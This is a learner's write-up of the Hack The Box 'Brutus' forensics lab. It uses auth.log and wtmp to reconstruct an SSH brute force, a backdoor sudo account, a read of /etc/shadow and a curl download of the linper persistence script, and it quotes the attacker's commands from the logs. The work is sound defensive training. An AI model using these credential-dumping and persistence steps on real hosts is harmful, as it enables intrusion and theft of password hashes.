# Sherlock 01 - Brutus (Hack The Box)

**Completed December 12, 2026** (sessions Dec 9, 10, 12)

**Platform:** Hack The Box Sherlocks - Brutus, DFIR, Very Easy, retired

**Evidence:** `auth.log` (385 lines) and `wtmp` from a Confluence server, plus HTB's `utmp.py` reader

## The Short Version

A Confluence server's SSH service was brute-forced from `65.2.161.68`. An
automated tool found the root password after 48 failed attempts, disconnected
within the same second, and about a minute later the operator came back by
hand. Working as root, they created a backdoor account called `cyberjunkie`,
gave it sudo rights, logged in with it, read `/etc/shadow`, and downloaded a
Linux persistence toolkit called linper. Nothing in the evidence shows the
toolkit being saved or run.

The part that made this worth doing was that the failed logins were the easy
bit. The real story sits in what happened after the one successful
authentication, and the two log files disagree with each other in useful ways.

## Why I Picked It

Brutus extends my Day 12 Linux work, where I attributed cron persistence with
`journalctl` and `stat`. It's also a credential attack, which lines up with the
password-spray playbook I'm building in Phase 16, just on Linux SSH instead of
Active Directory. It's retired, so a public write-up is allowed.

---

## 1. My Predictions Before Opening the Files

Before looking at either log, I wrote down what I expected:

> Initially I thought it was just a failed password. I think they would be
> coming from the same address / IP. After a successful login is
> authentication, I think they would use the tool's connection and try to move
> laterally, but if it was as a root user maybe that would be different.

That boils down to three testable guesses:

| # | Prediction |
|---|---|
| P1 | Failures show up as "Failed password" |
| P2 | They all come from the same IP |
| P3 | After getting in, the attacker keeps the tool's connection and moves laterally, possibly differently if the account is root |

Section 6 compares these against what the evidence actually showed.

---

## 2. Getting the Evidence Into the Lab

The archive went from my PC to `splunk-soc`, because reading `wtmp` needs
Linux tools and Ubuntu has them built in.

```powershell
scp ".\Brutus.zip" nikola@192.168.56.117:~/Brutus.zip
```

```bash
mkdir -p ~/sherlocks/brutus && mv ~/Brutus.zip ~/sherlocks/brutus/ && cd ~/sherlocks/brutus
sudo apt install -y 7zip
7z x -y Brutus.zip
```

Three small things went wrong on the way. My first attempt at the Linux
commands ran in PowerShell on my own PC, where `&&` isn't valid. `unzip`
wasn't installed on `splunk-soc`, and HTB archives often need 7-Zip anyway. The
first password attempt was wrong, which left three empty files behind, so the
second run used `-y` to overwrite them.

| File | Size | Modified |
|---|---|---|
| `auth.log` | 43,911 bytes | 2024-03-06 06:47:18 |
| `wtmp` | 11,136 bytes | 2024-03-06 06:47:26 |
| `utmp.py` | 3,154 bytes | 2025-04-30 08:51:29 |

![Extracted evidence files with sizes and modified dates](images/sherlock-01/01-evidence-files.png)

The modified dates mattered later. `auth.log` lines have no year
(`Mar  6 06:31:33`), and the file date is the evidence that these events
happened in March 2024.

---

## 3. The Brute Force

```bash
wc -l auth.log
grep -c "Failed password" auth.log
grep "Failed password" auth.log | head -5
grep "Failed password" auth.log | grep -oP 'from \K[0-9.]+' | sort | uniq -c | sort -rn
grep "Failed password" auth.log | grep -oP 'for (invalid user )?\K\S+' | sort | uniq -c | sort -rn
```

The file holds 385 events, and 48 of them are failed passwords. Every one of
those 48 came from `65.2.161.68`.

```
Mar  6 06:31:33 ip-172-31-35-28 sshd[2327]: Failed password for invalid user admin from 65.2.161.68 port 46392 ssh2
Mar  6 06:31:33 ip-172-31-35-28 sshd[2331]: Failed password for invalid user admin from 65.2.161.68 port 46436 ssh2
Mar  6 06:31:33 ip-172-31-35-28 sshd[2332]: Failed password for invalid user admin from 65.2.161.68 port 46444 ssh2
```

Two things stood out in those first lines. "Invalid user" means there's no
local account called `admin` on this server; a failure against a real account
just says `Failed password for root`. And the attempts land several per second,
each on its own source port and its own `sshd` process. A person can't type
like that, so this was a script running parallel connections.

| Username tried | Failures |
|---|---:|
| server_adm | 12 |
| svc_account | 11 |
| admin | 10 |
| backup | 9 |
| root | 6 |

`root` is the only real account on that list. The rest look like a wordlist of
common service and admin names.

![Failed logins by source IP and username](images/sherlock-01/03-failed-by-ip-and-user.png)

---

## 4. Four Successful Logins, Not One

```bash
grep "Accepted" auth.log
```

```
Mar  6 06:19:54 ip-172-31-35-28 sshd[1465]: Accepted password for root from 203.101.190.9 port 42825 ssh2
Mar  6 06:31:40 ip-172-31-35-28 sshd[2411]: Accepted password for root from 65.2.161.68 port 34782 ssh2
Mar  6 06:32:44 ip-172-31-35-28 sshd[2491]: Accepted password for root from 65.2.161.68 port 53184 ssh2
Mar  6 06:37:34 ip-172-31-35-28 sshd[2667]: Accepted password for cyberjunkie from 65.2.161.68 port 43260 ssh2
```

![The four accepted logins](images/sherlock-01/04-accepted-logins.png)

The 06:19:54 login came from a different IP, twelve minutes before the attack,
with no failed attempts from that address. That leans legitimate, and Section 5
settles how far.

The two attacker root logins needed a closer look:

```bash
grep -E "sshd\[(2411|2491)\]" auth.log
```

| Process | Opened | Closed | Duration | Disconnect message |
|---|---|---|---|---|
| sshd[2411] | 06:31:40 | 06:31:40 | 0 seconds | `Bye Bye` |
| sshd[2491] | 06:32:44 | 06:37:24 | about 4 min 40 s | `disconnected by user` |

The first one is the tool. It authenticated 7 seconds after the burst of
failures, confirmed the password worked, and hung up. That pattern is
consistent with an automated tool such as Hydra or Medusa, though nothing here
identifies which one. Just over a minute later the operator logged in by hand,
and that session lasted almost five minutes.

The source port changing between those logins means nothing on its own. Every
new SSH connection gets a random source port; the attacker doesn't choose it.

![The two attacker root sessions](images/sherlock-01/05-root-sessions.png)

### 4.1 What happened inside the manual session

```bash
grep -E "useradd|usermod|groupadd|passwd" auth.log
```

| Time | Event |
|---|---|
| 06:34:18 | Group and user `cyberjunkie` created (UID 1002, shell `/bin/bash`, `from=/dev/pts/1`) |
| 06:34:26 | Password set for `cyberjunkie` |
| 06:35:15 | `cyberjunkie` added to the `sudo` group |

![Backdoor account creation and sudo group change](images/sherlock-01/06-backdoor-account.png)

`/dev/pts/1` is an interactive terminal, so someone was typing these commands
live. The attacker already had root, so a second account only makes sense as
insurance: if the root password gets reset or root SSH logins get disabled,
`cyberjunkie` still gets them back in with full sudo rights. That's
persistence, not lateral movement. Everything here happens on one server.

### 4.2 What the backdoor account did

```bash
grep -E "sudo|COMMAND" auth.log
```

```
Mar  6 06:37:57 ip-172-31-35-28 sudo: cyberjunkie : TTY=pts/1 ; PWD=/home/cyberjunkie ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow
Mar  6 06:39:38 ip-172-31-35-28 sudo: cyberjunkie : TTY=pts/1 ; PWD=/home/cyberjunkie ; USER=root ; COMMAND=/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh
```

![Commands cyberjunkie ran through sudo](images/sherlock-01/07-sudo-commands.png)

Reading `/etc/shadow` exposes the password hashes for every local account,
which an attacker would want for offline cracking or for reuse on other
systems. They already knew root's password, so the hashes for `ubuntu` and any
service accounts were the likely prize.

The `curl` is where I had to be careful. linper is an open-source toolkit for
setting up Linux persistence, but this command has no `-o` and isn't piped into
`bash`, so it only printed the script to the screen. `auth.log` only records
commands run through `sudo`, which means I can show the script was
**downloaded**, but not that it was saved or run. Whether linper was executed is
unresolved. Closing it would take the host itself: crontabs,
`authorized_keys`, systemd units, and the bash history for root and
`cyberjunkie`.

---

## 5. What wtmp Added

```bash
last -f wtmp
utmpdump wtmp 2>/dev/null | grep -E "65.2.161.68|203.101.190.9"
```

`wtmp` is the historical record of every terminal login and logout, which made
it the right place to check the 06:19:54 login.

| Date | Account | From | Duration |
|---|---|---|---|
| Jan 25 | ubuntu, then root | 203.101.190.9 | 1 min, then 1 h 18 min |
| Feb 11 | root (x3) | 203.101.190.9 | up to 34 min |
| Mar 6 06:19 | root | 203.101.190.9 | still logged in |

![last -f wtmp login history](images/sherlock-01/08-last-wtmp.png)

Three separate visits over six weeks, a session right after each reboot, a
brief `ubuntu` login before the first root session, and no failed attempts at
all. That's the opposite of the attacker's pattern, and it strongly supports
`203.101.190.9` being the legitimate administrator. Confirming it outright
would need something outside these logs, such as the company's VPN or office
IP ranges.

Lining the two files up showed something I hadn't expected:

| Login | `auth.log` | `wtmp` | Difference |
|---|---|---|---|
| root, 203.101.190.9 | 06:19:54 | 06:19:55.151 | +1 s |
| root, tool | 06:31:40 | **no entry** | - |
| root, manual | 06:32:44 | 06:32:45.387 | +1 s |
| cyberjunkie | 06:37:34 | 06:37:35.475 | +1 s |

`auth.log` records the moment `sshd` accepts the password, cut to whole
seconds. `wtmp` records the moment the terminal session is set up, to the
microsecond. That's where the one-second gap comes from. The tool's login is
missing from `wtmp` entirely because it never asked for a terminal, which makes
"in `auth.log` but not in `wtmp`" a useful marker for automated access.

The `wtmp` timestamps end in `+00:00`, and the offset to `auth.log` is one
second rather than hours, so `auth.log` was written in UTC too.

![utmpdump timestamps for both IPs](images/sherlock-01/09-utmpdump.png)

---

## 6. What My Predictions Got Right and Wrong

| # | Prediction | Result | What the evidence actually showed |
|---|---|---|---|
| P1 | Failures show up as "Failed password" | **Right, but incomplete** | They did, but there were two kinds: failures against accounts that don't exist (`invalid user admin`) and failures against a real one (`root`). The difference told me which username was actually guessable |
| P2 | All from the same IP | **Right** | All 48 from `65.2.161.68`, and every later attacker login came from the same address. What I hadn't thought about was a second, legitimate IP in the same log |
| P3 | Attacker keeps the tool's connection and moves laterally | **Wrong on both counts** | The tool disconnected in 0 seconds and the operator came back in a new manual session. There was no lateral movement at all; the attacker stayed on one host and built persistence instead |

The nuance in P3 is the root part. My hunch that "root might be different" was
pointing at something real: root access is exactly what let the attacker
create accounts and grant sudo. I just had the wrong idea of what they'd do
with it. I expected them to leave the server. Instead they dug in.

---

## 7. Timeline (UTC)

| Time | Source | Activity |
|---|---|---|
| 06:17 | System | Instance boots (`wtmp`, minute precision). No `wtmp` entries between Feb 11 and Mar 6, consistent with it being offline |
| 06:19:54 | 203.101.190.9 (root) | Likely the legitimate admin logs in and leaves the session open |
| 06:31:33 | 65.2.161.68 | First `Failed password` in the log. Earlier `Invalid user` lines, if any, weren't checked |
| 06:31:40 | 65.2.161.68 (root) | Brute force succeeds; the tool authenticates and disconnects in 0 s, no terminal |
| 06:32:44 | 65.2.161.68 (root) | Operator logs in manually (`wtmp`: 06:32:45) |
| 06:34:18 - 06:35:15 | root on pts/1 | `cyberjunkie` created, password set, added to `sudo` |
| 06:37:24 | 65.2.161.68 (root) | Manual root session ends |
| 06:37:34 | 65.2.161.68 (cyberjunkie) | Logs in with the backdoor account (`wtmp`: 06:37:35) |
| 06:37:57 | cyberjunkie via sudo | `cat /etc/shadow` |
| 06:39:38 | cyberjunkie via sudo | `curl` downloads linper; execution not observed |

---

## 8. ATT&CK Mapping

| Technique | Evidence |
|---|---|
| T1110.001 Password Guessing | 48 failures from one IP across five usernames |
| T1078.003 Valid Accounts: Local Accounts | Root logins with the guessed password |
| T1136.001 Create Account: Local Account | `cyberjunkie` created at 06:34:18 |
| T1098 Account Manipulation | `cyberjunkie` added to `sudo` at 06:35:15 |
| T1003.008 OS Credential Dumping: /etc/passwd and /etc/shadow | `sudo cat /etc/shadow` |
| T1105 Ingress Tool Transfer | `sudo curl` of `linper.sh` |
| Possible, not observed: T1053.003 Cron, T1098.004 SSH Authorized Keys, T1546.004 Unix Shell Configuration Modification, T1543.002 Systemd Service | What linper sets up if it's run |

---

## 9. HTB Task Notes

| Task | Answer | Notes |
|---|---|---|
| Manual login time (`wtmp`) | 2024-03-06 06:32:45 | First tried 06:37:34, which was the wrong login and the wrong file |
| Session number for that login | 37 | From `grep "New session" auth.log`, the line at 06:32:44 |
| End of the attacker's first SSH session | 2024-03-06 06:37:24 | First tried 06:31:40, the tool's connection |
| Command run with sudo | `/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh` | |

`systemd-logind` numbered every login, including the tool's:

```bash
grep "New session" auth.log
```

| Time | Session | Account | Login |
|---|---:|---|---|
| 06:19:54 | 6 | root | Likely legitimate admin |
| 06:31:40 | 34 | root | The tool's 0-second connection |
| 06:32:44 | **37** | root | Attacker's manual session |
| 06:37:34 | 49 | cyberjunkie | Backdoor account |

![systemd-logind session numbers](images/sherlock-01/10-new-session.png)

---

## 10. Mistakes and Lessons

The manual login task caught me twice. First I gave the `auth.log` time for
the `cyberjunkie` login, then the `wtmp` time for the same wrong login. The
question wanted the first hands-on root session, and it wanted the terminal
time from `wtmp`, not the authentication time. I'd worked out the one-second
difference myself an hour earlier and still reached for the wrong number.

![Task 3: first answer rejected](images/sherlock-01/11-task3-wrong-answer.png)

The "first session" task tripped me the same way. I submitted the tool's
06:31:40 close, but HTB meant the first interactive session, so the answer was
the manual session's 06:37:24 close. The tool's connection did get a
`systemd-logind` session (34), but it never opened a terminal, which is why it's
also missing from `wtmp`. "Session" means different things to different logs,
and the question's wording is what decides which one counts.

![Task 7: tool session close rejected](images/sherlock-01/12-task7-wrong-answer.png)

The one that matters most outside a lab: I pasted log lines back into the
shell by accident. Because the `sudo` lines contain `;`, bash split them into
separate commands, and `PWD=/home/cyberjunkie` and `USER=root` actually ran as
variable assignments. My prompt started showing a folder that doesn't exist on
`splunk-soc`. Nothing harmful executed, because the `cat` and `curl` pieces
failed, but pasting attacker-controlled log text into a shell partly ran it.
Opening a fresh shell cleared it. I don't paste log text into a terminal now.

This also reminded me of my earlier web labs with flood attacks. In the logs
both look alike: a burst from one IP, faster than anyone could type. The
difference is the goal. With a flood, the noise is the attack. With a brute
force, the noise is cover, and the real story starts at the one `Accepted`
line.

---

## 11. How I'd Explain It in an Interview

> For my first Hack The Box Sherlock I investigated an SSH brute force on a
> Linux server using auth.log and wtmp. Before opening anything I wrote down
> predictions, and one of them was wrong in a useful way: I expected the
> attacker to keep the tool's connection and move to other machines. Instead
> the tool found the root password, disconnected in under a second, and the
> operator came back by hand to create a backdoor account with sudo, read
> /etc/shadow, and download a persistence toolkit.
>
> The most useful part was comparing the two logs. auth.log records when a
> password is accepted and wtmp records when a terminal session starts, so
> they're a second apart, and the tool's login only appears in auth.log
> because it never opened a terminal. I was also careful not to overclaim: the
> script was downloaded, but nothing shows it was run.
